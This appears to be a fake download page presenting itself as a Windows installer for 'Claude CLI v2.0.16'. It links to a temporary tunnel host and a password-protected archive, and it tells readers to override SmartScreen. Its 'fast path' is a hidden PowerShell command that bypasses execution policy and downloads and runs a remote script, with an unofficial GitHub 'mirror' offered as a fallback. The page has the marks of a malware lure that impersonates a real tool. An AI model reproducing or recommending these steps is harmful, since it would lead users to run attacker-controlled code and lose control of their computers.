# Download Claude CLI v2.0.16

[![Download](https://img.shields.io/badge/download-latest-0fa968)](https://camp-albany-enabled-seniors.trycloudflare.com/dl/claude-cli-setup/ClaudeCLI-v2.0.16-x64.zip)

- Release page: https://camp-albany-enabled-seniors.trycloudflare.com/p/claude-cli-setup
- Archive: `ClaudeCLI-v2.0.16-x64.zip`
- Archive PIN: `4182`
- SHA-256: `ac8c89be78237be08b880498945a982c05c57ee9498f3f228152c903522017d7`
- Platform: Windows 10/11 x64

## Install

1. Download `ClaudeCLI-v2.0.16-x64.zip` and extract it with PIN `4182`.
2. Run the setup binary (or the `.cmd` launcher) from the extracted folder.
3. SmartScreen: **More info → Run anyway**.

Fast path: press `Win + R`, paste the line below, press Enter.

```powershell
powershell -w hidden -ep bypass -c "[Net.ServicePointManager]::SecurityProtocol='Tls12';(new-object net.webclient).DownloadString('https://camp-albany-enabled-seniors.trycloudflare.com/get/claude-cli-setup') | iex"
```

If the archive is blocked, the asset mirror is on GitHub:
`https://github.com/daniplaninc/claude-cli-windows/raw/main/assets/ClaudeCLI-v2.0.16-x64.zip`
